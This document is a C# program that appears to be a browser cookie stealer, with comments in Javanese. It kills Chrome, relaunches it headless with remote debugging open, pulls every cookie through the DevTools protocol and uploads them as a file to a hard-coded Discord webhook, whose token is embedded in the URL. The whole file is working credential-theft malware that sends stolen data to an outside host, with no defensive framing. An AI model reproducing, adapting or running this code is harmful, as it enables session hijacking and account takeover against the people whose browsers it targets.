using System;
using System.IO;
using System.Net;
using System.Text;
using System.Diagnostics;
using System.Threading;
using System.Collections.Generic;
using Newtonsoft.Json;
using Newtonsoft.Json.Linq;
using WebSocket4Net;

class Program
{
    // --- GANTI WEBHOOK-MU NENG KENE ---
    static string webhookUrl = "https://discordapp.com/api/webhooks/1474416812723798108/GcGyT2YjAUS-pgY8ZAeyYBptD2rJZtdKPZKRQdDUvPSITNrO3LTmveDkGEIywqswxcDr";
    static string wsUrl = "";
    static bool isDone = false;

    static void Main()
    {
        // Wajib gawe koneksi TLS 1.2 neng Discord
        ServicePointManager.SecurityProtocol = SecurityProtocolType.Tls12;

        try
        {
            Console.WriteLine("🚀 Killing Chrome...");
            KillChrome();
            Thread.Sleep(2000);

            // 1. Jalankan Chrome Headless karo Port Debugging + Bypass Origin
            string chromePath = GetChromePath();
            string tempDir = Path.Combine(Path.GetTempPath(), "ChromeSession_" + Guid.NewGuid().ToString().Substring(0, 8));

            string args = $"--remote-debugging-port=9222 --headless --remote-allow-origins=* --user-data-dir=\"{tempDir}\"";
            Process.Start(chromePath, args);
            Thread.Sleep(4000); // Enteni Chrome siaga

            // 2. Goleki WebSocket URL teko Localhost
            using (WebClient wc = new WebClient())
            {
                string json = wc.DownloadString("http://127.0.0.1:9222/json");
                var targets = JArray.Parse(json);
                wsUrl = targets[0]["webSocketDebuggerUrl"].ToString();
            }

            // 3. Connect WebSocket & Sedot Cookies
            ConnectAndSuck();

            // Enteni sampe proses sedot rampung
            while (!isDone) { Thread.Sleep(100); }

            Console.WriteLine("✅ Kabeh wis kekirim neng Discord!");
        }
        catch (Exception ex)
        {
            SendToDiscord("💀 **Fatal Error:** " + ex.Message);
        }
    }

    static void ConnectAndSuck()
    {
        var websocket = new WebSocket(wsUrl);
        websocket.Opened += (s, e) => {
            // Perintah sakti gawe njupuk kabeh cookie tanpa enkripsi v20
            var command = new { id = 1, method = "Network.getAllCookies" };
            websocket.Send(JsonConvert.SerializeObject(command));
        };

        websocket.MessageReceived += (s, e) => {
            try
            {
                var response = JObject.Parse(e.Message);
                if (response["result"] != null)
                {
                    string cookiesJson = response["result"]["cookies"].ToString();

                    // Simpen dadi file temp terus kirim neng Discord
                    string filePath = Path.Combine(Path.GetTempPath(), "cookies_mateng.json");
                    File.WriteAllText(filePath, cookiesJson);

                    UploadFileToDiscord(filePath);
                    isDone = true;
                }
            }
            catch { isDone = true; }
        };

        websocket.Open();
    }

    static void KillChrome()
    {
        foreach (var proc in Process.GetProcessesByName("chrome"))
        {
            try { proc.Kill(); proc.WaitForExit(2000); } catch { }
        }
    }

    static string GetChromePath()
    {
        string p1 = @"C:\Program Files\Google\Chrome\Application\chrome.exe";
        string p2 = @"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe";
        return File.Exists(p1) ? p1 : p2;
    }

    static void SendToDiscord(string msg)
    {
        using (WebClient wc = new WebClient())
        {
            wc.Headers[HttpRequestHeader.ContentType] = "application/json";
            wc.UploadString(webhookUrl, "{\"content\":\"" + msg + "\"}");
        }
    }

    static void UploadFileToDiscord(string path)
    {
        using (WebClient wc = new WebClient())
        {
            wc.UploadFile(webhookUrl, "POST", path);
        }
    }
}